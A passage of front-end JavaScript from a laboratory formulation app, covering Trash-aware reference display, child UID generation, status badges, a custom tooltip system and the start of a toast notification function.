    if (u && u.workspaceId) return u.role !== 'viewer';
  } catch (_) {}
  return true;
}
function flMissingRefText(type, id) {
  const e = flTrashEntryFor(type, id);
  return e ? `${e.item.name || e.item.lotNumber || e.item.uid || 'Deleted record'} (in Trash)` : '—';
}
function flMissingRefHtml(type, id, fallback) {
  const e = flTrashEntryFor(type, id);
  if (!e) return fallback || '—';   // not in Trash: purged (callers may word that themselves)
  return `<span style="color:var(--text-muted)">${esc(e.item.name || e.item.lotNumber || e.item.uid || 'Deleted record')} (in Trash)</span>` +
    (_flCanRestore() ? ` · <a style="color:var(--primary);cursor:pointer" onclick="flRestoreRef('${escJsAttr(e.trashId)}')">Restore</a>` : '');
}
function flRestoreRef(trashId) {
  if (typeof restoreFromTrash !== 'function' || !restoreFromTrash(trashId)) return;
  if (typeof toast === 'function') toast((globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.message.toast.791d487447", { defaultValue: "Restored from Trash" }) : ('Restored from Trash')));
  try { navigate(currentView, typeof _currentParams !== 'undefined' ? _currentParams : null, true); } catch (_) {}
}
// Edit forms (35r): a reference <select> lists only live records, so a link to
// one in Trash showed as "— No Project —" / "— None —", and saving the form
// quietly cleared it; restoring the record later no longer reconnected it
// (reproduced: after one edit, a restored project got back 3 of its 4
// formulas). This adds the trashed record as a selected option so a save keeps
// the link. '' when the id is empty, live, or not in Trash. extraAttrs is raw
// attribute text for selects whose options carry data (e.g. data-formid).
function flTrashedOptionHtml(type, id, liveList, extraAttrs) {
  if (!id) return '';
  if ((liveList || []).some(r => r && r.id === id)) return '';
  const e = flTrashEntryFor(type, id);
  if (!e) return '';
  return `<option value="${esc(id)}" ${extraAttrs || ''} selected>${esc(e.item.name || e.item.uid || 'Deleted record')} (in Trash)</option>`;
}

// Composition rows anywhere in a formula's tree that point at a deleted
// ingredient or sub-formula. Cost, properties and a batch's weigh-out and stock
// deduction all skip them, silently, so a batch made now under-deducts.
function flMissingCompositionRefs(f, _seen) {
  const out = [];
  const seen = _seen || new Set();
  if (!f || typeof db === 'undefined' || !db || seen.has(f.id)) return out;
  seen.add(f.id);
  (f.composition || []).forEach(c => {
    if (!c) return;
    if (c.formulationId) {
      const sub = (db.formulations || []).find(x => x.id === c.formulationId);
      if (sub) { out.push(...flMissingCompositionRefs(sub, seen)); return; }
      const e = flTrashEntryFor('formulation', c.formulationId);
      out.push({ kind: 'sub-formula', id: c.formulationId, name: e ? (e.item.name || e.item.uid || '') : '', trashId: e ? e.trashId : null });
    } else if (c.ingredientId && !(db.ingredients || []).some(i => i.id === c.ingredientId)) {
      const e = flTrashEntryFor('ingredient', c.ingredientId);
      out.push({ kind: 'ingredient', id: c.ingredientId, name: e ? (e.item.name || e.item.uid || '') : '', trashId: e ? e.trashId : null });
    }
  });
  if (_seen) return out;
  const byId = new Map(); out.forEach(m => { if (!byId.has(m.id)) byId.set(m.id, m); });
  return [...byId.values()];
}
// context 'batch' (the New Batch form) or 'formula' (the Composition tab).
function flMissingRefsBannerHtml(f, context) {
  const miss = flMissingCompositionRefs(f);
  if (!miss.length) return '';
  const can = _flCanRestore();
  // Team (18 Oct): someone who may have hidden projects can't tell a deleted sub-formula from one in a
  // restricted project, so it isn't called deleted; js/pro asks the server and says which (fl_visibility).
  // Ingredients are never behind a wall.
  const caps = typeof window !== 'undefined' ? window.flMyCaps : null;
  const walls = Array.isArray(caps) && caps.indexOf('project.see_all') < 0;
  const maybeHidden = m => walls && !m.trashId && m.kind === 'sub-formula';
  const why = m => m.trashId ? 'in Trash' : maybeHidden(m)
    ? `<span class="fl-ref-why" data-table="formulations" data-id="${esc(m.id)}">permanently deleted, or in a restricted project you can’t see</span>`
    : 'permanently deleted';
  const item = m => `${m.name ? `<strong>${esc(m.name)}</strong>` : maybeHidden(m) ? `a ${m.kind}` : `a deleted ${m.kind}`} (${m.kind}, ${why(m)})` +
    (m.trashId && can ? ` · <a style="color:var(--primary);cursor:pointer" onclick="flRestoreRef('${escJsAttr(m.trashId)}')">Restore</a>` : '');
  const list = miss.slice(0, 4).map(item).join('; ') + (miss.length > 4 ? `; +${miss.length - 4} more` : '');
  const n = miss.length;
  const anyHidden = miss.some(maybeHidden);
  if (anyHidden) setTimeout(() => { try { window.__pro && window.__pro.explainMissingRefs && window.__pro.explainMissingRefs(); } catch (_) {} }, 0);
  const what = context === 'batch'
    ? (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.var.f37f302340", { defaultValue: "A batch made now leaves {{p0}} out of the weigh-out and the stock it deducts.", p0: n === 1 ? 'it' : 'them' }) : (`A batch made now leaves ${n === 1 ? 'it' : 'them'} out of the weigh-out and the stock it deducts.`))
    : (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.var.43d41723fe", { defaultValue: "Cost, properties and the stock a batch deducts leave {{p0}} out{{p1}}.", p0: n === 1 ? 'it' : 'them', p1: anyHidden ? '' : (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.var.4e0a932d68", { defaultValue: "until restored" }) : (' until restored')) }) : (`Cost, properties and the stock a batch deducts leave ${n === 1 ? 'it' : 'them'} out${anyHidden ? '' : ' until restored'}.`));
  return `<div class="fl-missing-refs" role="note" style="margin:0 0 12px;padding:9px 12px;background:var(--dk-amber-bg2, #fef3c7);border:1px solid var(--dk-amber-line, #fcd34d);border-radius:10px;font-size:12.5px;line-height:1.5;color:var(--dk-amber-fg, #78350f)">` +
    `<span class="fl-warn" aria-hidden="true"></span> ${n === 1 ? 'A row points' : `${n} rows point`} at ${anyHidden ? 'a record you can\u2019t open' : 'a deleted record'}: ${list}. ${what}</div>`;
}

// Called when records leave for good (Trash purge / empty): remember the
// highest number each prefix ever used, so it is never handed out again.
function flRetireUids(items) {
  if (typeof db === 'undefined' || !db) return false;
  let changed = false;
  (items || []).forEach(it => {
    const uid = it && typeof it.uid === 'string' ? it.uid : '';
    const m = uid.match(/^([A-Z][A-Z0-9]*)-(\d+)$/);
    if (m) {
      const n = parseInt(m[2], 10);
      if (!db.uidHighWater || typeof db.uidHighWater !== 'object') db.uidHighWater = {};
      if (!(n <= (+db.uidHighWater[m[1]] || 0))) { db.uidHighWater[m[1]] = n; changed = true; }
      return;
    }
    // A child UID (genChildUid: BATCH-004-A, BATCH-001.2): retire its suffix
    // under its parent, so the next derived batch / sample doesn't take it (35o).
    const cut = Math.max(uid.lastIndexOf('.'), uid.lastIndexOf('-'));
    if (cut <= 0) return;
    const key = uid.slice(0, cut + 1), tail = uid.slice(cut + 1);
    if (!/^([A-Z]|\d+)$/.test(tail)) return;
    if (!db.uidRetiredChildren || typeof db.uidRetiredChildren !== 'object') db.uidRetiredChildren = {};
    const list = db.uidRetiredChildren[key] || (db.uidRetiredChildren[key] = []);
    if (!list.includes(tail)) { list.push(tail); changed = true; }
  });
  if (changed) {
    try { if (typeof window !== 'undefined' && window.__pro && typeof window.__pro.onSettingsChanged === 'function') window.__pro.onSettingsChanged(); } catch (_) {}
  }
  return changed;
}

// Suggest a child UID under a parent. Used when creating a derived
// batch (separator '-' = "came from this batch via a process") or a
// sample inside a batch (separator '.' = "replicate of this batch").
// The visual distinction lets a tech read `BTCH-004-A.3` and know
// "third aliquot of the A-line derived from BTCH-004" without opening
// the lineage card.
//
// Suffix scheme follows the separator's semantic:
//   '-' (variant / derivation): A, B, … Z, then numeric 001+ once
//       alphabetic suffixes are exhausted. Letters read as natural
//       lab labels for sister processes ("aliquot A vs. aliquot B").
//   '.' (replicate): numeric 1, 2, 3, … Replicates are inherently
//       ordered and labs already say "rep 1", "rep 2".
// Skips suffixes already in use under this parent (sparse holes from
// deletions are filled in order, alpha first).
function genChildUid(parentUid, list, separator) {
  if (!parentUid) return '';
  const sep = separator || '-';
  // Find existing siblings: UIDs that start with `${parentUid}${sep}` and
  // have nothing else between (a grandchild like `PARENT-A-B` should not
  // collide with picking the next child suffix `B` under the parent).
  const prefix = parentUid + sep;
  const taken = new Set();
  // Never reissued (35o): siblings in Trash hold their suffix, and a purged
  // sibling's suffix is retired (db.uidRetiredChildren, synced with the Lab
  // defaults). "Filling holes from deletions" used to hand a deleted sample's
  // BATCH-001.2 to the next sample, so its label opened the wrong record.
  try { ((typeof db !== 'undefined' && db && db.uidRetiredChildren) || {})[prefix]?.forEach(t => taken.add(String(t))); } catch (_) {}
  [...list, ..._uidTrashItems()].forEach(x => {
    const u = (x && x.uid) || '';
    if (!u.startsWith(prefix)) return;
    const tail = u.slice(prefix.length);
    // Reject tails that contain the separator again (those are grandchildren)
    if (tail.includes(sep)) return;
    // Reject tails containing the *other* separator too — a sample on a
    // derived batch (`PARENT-A.1`) shouldn't be considered a sibling when
    // we're picking the next derived batch suffix under PARENT.
    const otherSep = sep === '-' ? '.' : '-';
    if (tail.includes(otherSep)) return;
    taken.add(tail);
  });
  if (sep === '.') {
    // Numeric replicate scheme. Fill the lowest unused positive integer.
    for (let n = 1; n < 10000; n++) {
      if (!taken.has(String(n))) return `${prefix}${n}`;
    }
    return `${prefix}1`; // unreachable safety
  }
  // Default (hyphen) variant scheme: A..Z, then numeric overflow.
  for (let i = 0; i < 26; i++) {
    const letter = String.fromCharCode(65 + i);
    if (!taken.has(letter)) return `${prefix}${letter}`;
  }
  const nums = [...taken]
    .map(t => t.match(/^(\d+)$/))
    .filter(Boolean)
    .map(m => parseInt(m[1], 10));
  const next = (nums.length ? Math.max(...nums) : 0) + 1;
  return `${prefix}${String(next).padStart(3, '0')}`;
}

function statusBadge(status) {
  const map = { 'Draft':'badge-gray', 'Active':'badge-green', 'Approved':'badge-green', 'Under Review':'badge-amber', 'Archived':'badge-gray' };
  const cls = map[status] || 'badge-gray';
  return status ? `<span class="badge ${cls}">${esc(status)}</span>` : '—';
}
function sampleStatusBadge(status) {
  const map = { 'Prepared':'badge-blue', 'In Testing':'badge-amber', 'Completed':'badge-green', 'Failed':'badge-red', 'Discarded':'badge-gray' };
  const cls = map[status] || 'badge-gray';
  return status ? `<span class="badge ${cls}">${esc(status)}</span>` : '—';
}
function pfBadge(pf) {
  const map = { 'Pass':'badge-green', 'Fail':'badge-red', 'Pending':'badge-amber', 'N/A':'badge-gray' };
  const cls = map[pf] || 'badge-gray';
  return pf ? `<span class="badge ${cls}">${esc(pf)}</span>` : '<span class="badge badge-gray">Pending</span>';
}
function batchStatusBadge(status) {
  const map = { 'Planned':'badge-gray', 'In Progress':'badge-amber', 'Completed':'badge-green', 'Failed':'badge-red', 'Cancelled':'badge-gray' };
  const cls = map[status] || 'badge-gray';
  return status ? `<span class="badge ${cls}">${esc(status)}</span>` : '—';
}

// Dark mode: the bar fills are Tailwind *-300 pastels. On a dark track equal lightness
// does not read as equal colour — pale blue looks grey-white beside amber and green,
// so the Ingredients / Batches bars looked like another scheme from Steps / Samples
// (Jun, 2026-10-13). Each fill reads a --dk-mb-<hex> token: the -400 shade under
// html[data-theme="dark"] (css/styles.css), the original colour in light.
// Written out in full: the dark-token ratchet (test/dark-mode-stage2) reads token names here.
const _MINIBAR_DK = {
  '#93c5fd': 'var(--dk-mb-93c5fd, #93c5fd)', '#fcd34d': 'var(--dk-mb-fcd34d, #fcd34d)',
  '#86efac': 'var(--dk-mb-86efac, #86efac)', '#a5b4fc': 'var(--dk-mb-a5b4fc, #a5b4fc)',
  '#6ee7b7': 'var(--dk-mb-6ee7b7, #6ee7b7)', '#a78bfa': 'var(--dk-mb-a78bfa, #a78bfa)',
};
function miniBar(value, max, color, label) {
  // Escaped: MW / density arrive as text from imports and other members' rows.
  const shown = esc(String(label != null ? label : value));
  color = _MINIBAR_DK[String(color || '').toLowerCase()] || color;
  const n = parseFloat(value);
  if (isNaN(n) || !max) return `<span style="font-size:13px;color:var(--dk-text-3, #475569)">${shown}</span>`;
  const pct = Math.min(100, Math.round((n / max) * 100));
  return `<div style="display:flex;align-items:center;gap:6px">
    <div style="width:48px;height:6px;background:var(--dk-raised-2, #e2e8f0);border-radius:2px;overflow:hidden;flex-shrink:0">
      <div style="width:${pct}%;height:100%;background:${color};border-radius:0 2px 2px 0;transition:width .2s"></div>
    </div>
    <span style="font-size:12px;color:var(--dk-text-3, #475569)">${shown}</span>
  </div>`;
}

// A value that may be absent. Real data gets the value colour; absence gets the
// muted one. Rendering a bare em-dash at full strength makes an empty field
// look as substantial as a filled one, which is how a mostly-empty record ends
// up reading as mostly-populated.
// Returns HTML — do NOT wrap the result in esc().
function orDash(v) {
  const s = (v == null ? '' : String(v)).trim();
  return s ? esc(s) : '<span style="color:var(--text-muted)">—</span>';
}

// Click-to-copy badge for a UID.
// The text is var(--text), NOT var(--text-muted): a UID is real data, and
// --text-muted is the colour this app paints LABELS in, so a muted badge reads
// as a disabled field rather than as a value.
function uidBadge(uid) {
  if (!uid) return orDash('');
  // translate="no": a UID (FRM-0001) is an identifier, not prose — browser
  // page-translation must leave it verbatim, or the record can't be found.
  return `<span translate="no" title="${flMsg('ui.util.click_to_copy', null, "Click to copy")}" onclick="copyUid('${escJsAttr(uid)}')" style="cursor:pointer;font-family:monospace;font-size:12px;background:var(--dk-raised, #f1f5f9);border:1px solid var(--border);border-radius:6px;padding:2px 7px;color:var(--text);user-select:none;white-space:nowrap">${esc(uid)}</span>`;
}

// Navigation variant of uidBadge: a monospace ID badge that OPENS the
// record on click (matching the main list tables). Use this in TABLE rows
// where the row represents a navigable record; keep uidBadge (click-to-copy)
// for detail-page headers, where there's no row to open.
function uidNavBadge(uid, view, id) {
  if (!uid) return '—';
  return `<a translate="no" style="cursor:pointer;font-family:monospace;font-size:12px;background:var(--dk-raised, #f1f5f9);border:1px solid var(--border);border-radius:6px;padding:2px 7px;color:var(--primary);text-decoration:none;white-space:nowrap" onclick="navigate('${view}','${id}')">${esc(uid)}</a>`;
}

// ----------------------------------------------------------------
// Toast — non-blocking notice, replaces toast(). Stacks bottom-right,
// auto-dismisses (longer for longer messages), click to dismiss. Survives
// view re-renders / navigation (appended to <body>). z-index sits above the
// modal backdrop so "saved" confirmations show over open modals. Type is
// auto-classified from the message (✓ → success, ⚠/fail/cannot → error)
// unless passed explicitly ('success' | 'error' | 'info').
// ============================================================
// Custom tooltip (data-tip) — a styled, instant, viewport-clamped tooltip for
// any element carrying a `data-tip` attribute. A better home for long
// explanations than the native `title` (slow ~1s delay, plain, clips, dead on
// touch). Delegated so it works for dynamically-rendered content; a blank line
// in the text starts a new paragraph. Also fires on keyboard focus and tap.
// ============================================================
(function () {
  if (typeof document === 'undefined' || window._flTipWired) return;
  window._flTipWired = true;
  let tipEl = null, showTimer = null, curTarget = null, pendingTarget = null;
  // Last known pointer position. The tip anchors to the CURSOR horizontally, not
  // the element centre: many triggers are wide (a full-width toolbar group, a
  // half-width tab, a 100%-width collapsible header), and centring over those put
  // the tip out in blank space far from what you were pointing at. Anchoring to
  // the pointer keeps it under the thing you're actually hovering. Keyboard focus
  // has no pointer, so it falls back to the element centre.
  let ptrX = 0, ptrY = 0, havePtr = false;
  // Dwell before showing: the tip only appears once the pointer has been roughly
  // STILL over a target for SHOW_DELAY ms. Scanning across a dense grid (the
  // correlation heatmap tips every cell, so does any table of controls) then shows
  // nothing until you actually stop on something — no train of tips chasing the
  // cursor. schedX/Y is where the current wait began; a move beyond DWELL_SLOP
  // restarts it, so real scanning resets the timer but hand jitter doesn't.
  // A plain `title` (adopted below) waits about as long as the browser's own tooltip did: at 380 ms every label,
  // count and date on a page spoke up as the pointer crossed it (Jun, 18 Nov: "much louder"). A data-tip is the
  // explanation someone stopped for, so it keeps the short wait.
  const SHOW_DELAY = 380, TITLE_DELAY = 950, DWELL_SLOP = 4;
  let schedX = 0, schedY = 0;
  // Pressed (51f): a click hides the tip at once and keeps it hidden until the pointer leaves where it pressed,
  // even when the click re-draws the button (a new element under a still pointer read as a fresh hover) or the
  // handler stops the click before it reaches the document.
  let pressed = null;   // { el, r: the pressed element's box }
  function inPressed() {
    if (!pressed) return false;
    const r = pressed.r, m = 2;
    if (ptrX >= r.left - m && ptrX <= r.right + m && ptrY >= r.top - m && ptrY <= r.bottom + m) return true;
    pressed = null; return false;
  }
  function schedule(target) {
    if (inPressed()) return;
    pendingTarget = target; schedX = ptrX; schedY = ptrY;
    if (showTimer) clearTimeout(showTimer);
    showTimer = setTimeout(() => { pendingTarget = null; if (target.isConnected && !inPressed()) show(target, true); }, target.hasAttribute('data-tip') ? SHOW_DELAY : TITLE_DELAY);
  }
  const esc = (s) => String(s).replace(/[&<>"]/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c]));

  // Plain `title` tooltips in the same dark style (15 Nov). The browser's own are white whatever the theme (bright
  // boxes in Dark), wait about a second, and showed beside a data-tip on elements carrying both. While the pointer
  // or focus is on an element, its title moves to data-fl-tt (so the browser shows nothing) and comes back on leave,
  // so code that reads or rewrites a title keeps working. An icon-only control also gets the title as its aria-label,
  // the name a screen reader read from it. Opt out with data-native-title.
  const TIP_SEL = '[data-tip], [data-fl-tt]';
  const stashed = new Set();
  function adoptTitles(from) {
    let el = from && from.closest ? from.closest('[title]') : null;
    while (el) {
      const t = el.getAttribute('title');
      if (t && !el.hasAttribute('data-native-title') && el.tagName !== 'IFRAME' && el.tagName !== 'OPTION' && !el.closest('svg')) {
        el.setAttribute('data-fl-tt', t);
        el.removeAttribute('title');
        stashed.add(el);
        const control = el.tagName === 'BUTTON' || el.tagName === 'A' || el.getAttribute('role') === 'button' || el.hasAttribute('onclick');
        if (control && !(el.textContent || '').trim() && !el.hasAttribute('aria-label') && !el.hasAttribute('aria-labelledby')) el.setAttribute('aria-label', t);
      }
      el = el.parentElement ? el.parentElement.closest('[title]') : null;
    }
  }
  let overEl = null;   // what the pointer is on: its titles stay stashed while focus moves elsewhere
  function restoreTitles(keepInside) {
    stashed.forEach(el => {
      if (keepInside && el.contains(keepInside)) return;
      if (overEl && keepInside !== overEl && el.contains(overEl)) return;
      const t = el.getAttribute('data-fl-tt');
      el.removeAttribute('data-fl-tt');
      if (t != null && !el.hasAttribute('title')) el.setAttribute('title', t);   // rewritten meanwhile: the new one stands
      stashed.delete(el);
    });
  }
  const tipText = (el) => el.getAttribute('data-tip') || el.getAttribute('data-fl-tt') || '';

  function ensureEl() {
    if (tipEl) return tipEl;
    tipEl = document.createElement('div');
    tipEl.className = 'fl-dtip';
    tipEl.setAttribute('role', 'tooltip');
    document.body.appendChild(tipEl);
    return tipEl;
  }
  function position(target, useCursor) {
    const el = tipEl, r = target.getBoundingClientRect();
    const tw = el.offsetWidth, th = el.offsetHeight, pad = 8;
    // Vertical: above the element, flipping below when there's no room. Clamp the
    // anchor X to within the element so a pointer near a wide element's far edge
    // still yields a tip that visually belongs to it.
    let top = r.top - th - 8, below = false;
    if (top < pad) { top = r.bottom + 8; below = true; }              // flip below if no room above
    top = Math.min(top, window.innerHeight - th - pad);
    let anchorX;
    if (useCursor && havePtr) anchorX = Math.max(r.left, Math.min(ptrX, r.right));
    else anchorX = r.left + r.width / 2;
    let left = anchorX - tw / 2;
    left = Math.max(pad, Math.min(left, window.innerWidth - tw - pad));
    el.style.top = Math.round(top) + 'px';
    el.style.left = Math.round(left) + 'px';
    el.classList.toggle('fl-dtip-below', below);
  }
  // `data-tip-cropped`: the tip only repeats the element's own text, so show it
  // only when that text is actually cut off (a long name in a narrow select).
  let measureCtx = null;
  function isCropped(el) {
    if (el.tagName === 'SELECT') {
      const o = el.options[el.selectedIndex]; if (!o) return false;
      const cs = getComputedStyle(el);
      measureCtx = measureCtx || document.createElement('canvas').getContext('2d');
      measureCtx.font = `${cs.fontWeight} ${cs.fontSize} ${cs.fontFamily}`;
      const avail = el.clientWidth - (parseFloat(cs.paddingLeft) || 0) - (parseFloat(cs.paddingRight) || 0);
      return measureCtx.measureText(o.text).width > avail;
    }
    // A middle-cut name (flMidNameHtml) crops its head, not the element itself (52d).
    const mid = el.querySelector && el.querySelector('.fl-mid-a');
    if (mid && mid.scrollWidth > mid.clientWidth + 1) return true;
    // Cut off sideways, or in height (a card name clamped to three lines), itself or the piece inside that holds the text.
    const cut = n => n.scrollWidth > n.clientWidth + 1 || n.scrollHeight > n.clientHeight + 1;
    return cut(el) || [...(el.children || [])].some(cut);
  }
  // A tip that says only what the element already shows (a name on a card, a value in a table cell) is noise unless
  // that text is cut off (Jun, 17 Nov: "need to be quieter"). Compared without case, punctuation or the favorite star.
  const _tipNorm = s => String(s || '').toLowerCase().replace(/[^\p{L}\p{N}]+/gu, ' ').trim();
  function repeatsOwnText(target, txt) {
    if (target.tagName === 'SELECT' || target.tagName === 'INPUT' || target.tagName === 'TEXTAREA') return false;
    const own = _tipNorm(target.innerText != null ? target.innerText : target.textContent);
    return !!own && own === _tipNorm(txt);
  }
  // A tooltip has to ADD something (Jun, 18 Nov: "if buttons are clear, no tooltip needed ... Tooltip has to be
  // additional information"). On a control (button, link, tab, anything clickable) the tip is weighed against the
  // label: drop the label's own words and the filler ("click to", "open the", "show all"), and what is left must be
  // 3+ words for a plain title beside a label, 2+ for a data-tip or an icon-only control. A data-tip that shares no
  // word with its label is a definition (MIX: "Mixture") and always shows. Names, values and form fields are not
  // controls: their tips say what the thing is, and stay.
  const _TIP_FILLER = new Set(('a an the to of for in on at by with from as is are be it its this that these those and or your you all any ' +
    'click clicks clicking tap press open opens opening go goes show shows showing view views see here there list page select choose pick set ' +
    'toggle switch use button link menu tab row item items new add create edit change more less only just close collapse expand hide remove ' +
    'delete clear dismiss action actions option options search download save export print copy about').split(' '));
  const _tipWords = s => String(s || '').toLowerCase().replace(/[^\p{L}\p{N}]+/gu, ' ').trim().split(' ').filter(Boolean).map(w => (w.length > 3 ? w.replace(/(es|s)$/, '') : w));
  function addsNothing(target, txt) {
    if (!target.matches || !target.matches('button, a, [role="button"], [role="tab"], [onclick], summary, .nav-item')) return false;
    if (target.matches('select, input, textarea')) return false;
    const own = new Set(_tipWords(target.innerText != null ? target.innerText : target.textContent));
    const labeled = [...own].some(w => w.length > 1 && /\p{L}/u.test(w));   // "‹", "✕", "• G H K" are icons, not labels
    const tip = _tipWords(txt);
    // A label's word in another form is still the label's word: "favorited" beside "Favorites".
    const ownList = [...own];
    const inLabel = w => own.has(w) || (w.length >= 5 && ownList.some(o => o.length >= 5 && o.slice(0, 5) === w.slice(0, 5)));
    const left = tip.filter(w => !inLabel(w) && !_TIP_FILLER.has(w));
    const isTitle = !target.hasAttribute('data-tip');
    // A button with a label says what it does (Jun, 18 Nov, on Formula / Batch / Sample: "no need for tooltip ...
    // further tighten"): no tip at all, whatever it says. Three cases still speak: a button that cannot be pressed
    // (the tip is why), a Pro note, and one marked data-tip-keep on purpose. Record links and clickable values are
    // not buttons and fall through to the word test below.
    if (own.size && target.matches('button, [role="button"], [role="tab"], .btn, summary, .nav-item')) {   // any text at all: "A–Z" is a label
      if (target.hasAttribute('data-tip-keep')) return false;
      if (/\bPro\b/.test(String(txt))) return false;
      let off = target.disabled || target.getAttribute('aria-disabled') === 'true' || target.matches('.disabled, .is-disabled, .locked, .is-locked, .viz-plot-chip-na');
      try { off = off || getComputedStyle(target).cursor === 'not-allowed'; } catch (_) {}   // not opacity: PNG / Add note sit faint until pointed at
      return !off;
    }
    // A definition: no filler, no word of the label.
    if (!isTitle && labeled && left.length && !tip.some(w => inLabel(w) || _TIP_FILLER.has(w))) return false;
    return left.length < (isTitle && labeled ? 3 : 2);
  }
  try { window.flTipAddsNothing = addsNothing; } catch (_) {}
  function show(target, useCursor) {
    const cropOnly = target.hasAttribute('data-tip-cropped');
    // A cropped-only select with an empty data-tip shows its selected choice.
    const txt = tipText(target)
      || (cropOnly && target.tagName === 'SELECT' && target.options[target.selectedIndex] ? target.options[target.selectedIndex].text : '');
    if (!txt) return;
    if ((cropOnly || repeatsOwnText(target, txt)) && !isCropped(target)) return;
    if (!cropOnly && !repeatsOwnText(target, txt) && addsNothing(target, txt)) return;
    const el = ensureEl();
    el.innerHTML = txt.split(/\n{2,}/).map(p => `<span class="fl-dtip-p">${esc(p).replace(/\n/g, '<br>')}</span>`).join('');
    el.style.visibility = 'hidden';
    el.classList.add('fl-dtip-on');
    curTarget = target;
    // Re-drawn away before it showed: no tip, rather than one placed against nothing (the top-left corner).
    requestAnimationFrame(() => { if (curTarget !== target) return; if (!target.isConnected) { hide(); return; } position(target, useCursor); el.style.visibility = ''; });
  }
  function hide() {
    if (showTimer) { clearTimeout(showTimer); showTimer = null; }
    curTarget = null; pendingTarget = null;
    if (tipEl) tipEl.classList.remove('fl-dtip-on');
  }
  document.addEventListener('pointerdown', (e) => {
    ptrX = e.clientX; ptrY = e.clientY; havePtr = true;
    const t = e.target.closest && e.target.closest(TIP_SEL);
    hide();
    // Any control pressed, not only one with a tip: a click that re-draws the bar (Discuss opening its panel) slides
    // another button under the still pointer, and that is not a hover either.
    const p = t || (e.target.closest && e.target.closest('button, a, [onclick], [role="button"]'));
    pressed = p ? { el: p, r: p.getBoundingClientRect() } : null;
  }, true);
  document.addEventListener('mousemove', (e) => {
    ptrX = e.clientX; ptrY = e.clientY; havePtr = true;
    if (pressed) inPressed();   // leaving the pressed spot lifts the hold
    // Its element was re-rendered away (no mouseout fires for a removed node):
    // don't leave the tip floating over whatever replaced it.
    if (curTarget && !curTarget.isConnected) hide();
    // While a tip is still waiting to appear, a real move (beyond jitter slop)
    // restarts the dwell — so the pointer must settle before anything shows.
    if (pendingTarget && (Math.abs(ptrX - schedX) > DWELL_SLOP || Math.abs(ptrY - schedY) > DWELL_SLOP)) {
      schedule(pendingTarget);
    }
  }, true);
  document.addEventListener('mouseover', (e) => {
    overEl = e.target;
    restoreTitles(e.target);
    adoptTitles(e.target);
    const t = e.target.closest && e.target.closest(TIP_SEL);
    if (!t || t === curTarget) return;
    ptrX = e.clientX; ptrY = e.clientY; havePtr = true;
    schedule(t);
  }, true);
  document.addEventListener('mouseout', (e) => {
    const t = e.target.closest && e.target.closest(TIP_SEL);
    if (t) hide();
    if (!e.relatedTarget) { overEl = null; restoreTitles(null); }   // left the window
  }, true);
  // Keyboard focus only: a mouse click focuses the button too, and that re-showed the tip it had just hidden.
  document.addEventListener('focusin', (e) => {
    adoptTitles(e.target);
    const t = e.target.closest && e.target.closest(TIP_SEL);
    if (!t || inPressed()) return;
    let kb = true; try { kb = e.target.matches(':focus-visible'); } catch (_) {}
    if (kb) show(t, false);
  });
  document.addEventListener('focusout', (e) => { hide(); restoreTitles(e.relatedTarget || null); });
  // Tap on touch devices toggles the tip on NON-interactive elements. On a
  // button/link/control the click does its own job, so just dismiss any tip.
  document.addEventListener('click', (e) => {
    // A click that rewrites the title under a still pointer ("Show filters" → "Hide filters"): take the new one too.
    // The click may re-draw it, so look again at what is under the pointer.
    setTimeout(() => { const at = havePtr ? document.elementFromPoint(ptrX, ptrY) : null; if (at) { overEl = at; adoptTitles(at); } }, 0);
    const t = e.target.closest && e.target.closest(TIP_SEL);
    if (!t) { hide(); return; }
    if (t.closest('button, a, label, input, select, textarea, [onclick], [role="button"]')) { hide(); return; }
    ptrX = e.clientX; ptrY = e.clientY; havePtr = true;
    if (curTarget === t) hide(); else show(t, true);
  });
  window.addEventListener('scroll', hide, true);
  window.addEventListener('resize', hide);
})();

// toast(msg, type, opts) — the app's one notice. type: 'success' | 'error' | 'info', guessed from the text when left
// out (a leading ✓ = success; ⚠ or failed / cannot / invalid … = error). The leading ✓ / ⚠ is dropped from what shows:
// the round icon says it. opts.duration (ms) overrides the timing; opts.action = { label, onClick } adds a button that
// dismisses the toast and runs onClick. Returns the toast's slot: el.querySelector('.toast-close').click() dismisses it,
// and a .toast-action button a caller adds to it (the older way) is moved onto the toast.
//
// Each toast is a still SLOT holding the × hitbox and a FACE that does every motion (slides in from the right, out to
// the right, glides when the stack shifts), so the × never moves under a pointer clearing a pile of them. Hover: the
// face grows a little and the countdown line stops. A click (or, on touch, a hold) opens it as a bigger box at the side
// over a darkened page, which stays until dismissed. Success / info stay 5 s, errors 7 s, long text ~70 ms a character
// (15 s cap), action toasts 12 s; the timer pauses on hover and in a hidden tab.
const _FL_TOAST_IC = { success: '✓', error: '!', info: 'i' };
// FLIP the faces in the stack: run change(), then glide each face from where it was to where its slot is now.
function _flToastShift(stack, change) {
  if (!stack.querySelectorAll || !stack.getBoundingClientRect) { change(); return; }
  const before = new Map();
  stack.querySelectorAll(':scope > .toast-slot').forEach(t => before.set(t, t.getBoundingClientRect().top));
  change();
  stack.querySelectorAll(':scope > .toast-slot').forEach(t => {
    if (!before.has(t)) return;
    const d = before.get(t) - t.getBoundingClientRect().top; if (!d) return;
    const f = t.querySelector(':scope > .toast'); if (!f) return;
    f.style.transition = 'none'; f.style.transform = `translateY(${d}px)`;
    f.getBoundingClientRect(); f.style.transition = ''; f.style.transform = '';
  });
}
function toast(msg, type, opts) {
  msg = (msg == null ? '' : String(msg));
  opts = opts || {};
  if (!type) {
    if (/^\s*✓/.test(msg)) type = 'success';
    else if (/^\s*⚠/.test(msg) || /\b(fail|failed|cannot|can'?t|couldn'?t|invalid|unable|error)\b/i.test(msg)) type = 'error';
    else type = 'info';
  }
  if (!_FL_TOAST_IC[type]) type = 'info';
  const shown = msg.replace(/^\s*(✓|⚠️?)\s*/, '');
  let stack = document.getElementById('toast-stack');
  if (!stack) {
    stack = document.createElement('div');
    stack.id = 'toast-stack';
    stack.className = 'toast-stack';
    stack.setAttribute('role', 'status');
    document.body.appendChild(stack);
  }
  const slot = document.createElement('div');
  slot.className = 'toast-slot';
  const face = document.createElement('div');
  face.className = 'toast toast-in toast-' + type;
  const ic = document.createElement('span'); ic.className = 'toast-ic'; ic.setAttribute('aria-hidden', 'true'); ic.textContent = _FL_TOAST_IC[type];
